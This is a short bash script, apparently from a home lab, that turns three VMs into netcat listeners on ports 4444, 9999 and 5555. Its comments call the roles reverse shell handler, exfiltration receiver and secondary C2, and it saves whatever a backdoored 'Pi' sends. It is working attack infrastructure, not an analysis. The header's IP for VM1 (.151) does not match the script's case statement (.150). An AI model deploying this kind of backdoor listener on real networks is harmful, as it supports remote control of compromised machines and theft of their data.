#!/bin/bash
# =============================================================
# backdoor_vm_receiver.sh
# Run on ALL THREE VMs to listen for backdoor connections from Pi
#
# VM1 (192.168.1.151): port 4444 — reverse shell handler
# VM2 (192.168.1.156): port 9999 — exfil receiver
# VM3 (192.168.1.170): port 5555 — secondary C2
#
# Usage: sudo bash backdoor_vm_receiver.sh
# =============================================================

# Auto-detect which VM this is
MY_IP=$(hostname -I | awk '{print $1}')

case $MY_IP in
    "192.168.1.150") PORT=4444; ROLE="reverse_shell" ;;
    "192.168.1.156") PORT=9999; ROLE="exfil_receiver" ;;
    "192.168.1.170") PORT=5555; ROLE="secondary_c2" ;;
    *) echo "Unknown VM IP: $MY_IP"; exit 1 ;;
esac

SAVE_DIR="/tmp/backdoor_received"
DURATION=360000
mkdir -p "$SAVE_DIR"

echo "============================================"
echo "Backdoor Receiver — $MY_IP"
echo "Role:     $ROLE"
echo "Port:     $PORT"
echo "Duration: ${DURATION}s"
echo "Saving:   $SAVE_DIR"
echo "============================================"
echo ""

END=$((SECONDS + DURATION))
SESSION=0

while [ $SECONDS -lt $END ]; do
    SESSION=$((SESSION + 1))
    OUTFILE="$SAVE_DIR/${ROLE}_session_${SESSION}.txt"

    echo "[*] Waiting for connection (session $SESSION) on port $PORT..."

    # Listen for connection, save data, auto-close after 10s idle
    nc -l -p "$PORT" -w 10 > "$OUTFILE" 2>/dev/null

    if [ -s "$OUTFILE" ]; then
        BYTES=$(wc -c < "$OUTFILE")
        echo "[+] Received ${BYTES} bytes → $OUTFILE"
    else
        rm -f "$OUTFILE"
    fi
done

echo "[*] Done — received files:"
ls -lh "$SAVE_DIR/"
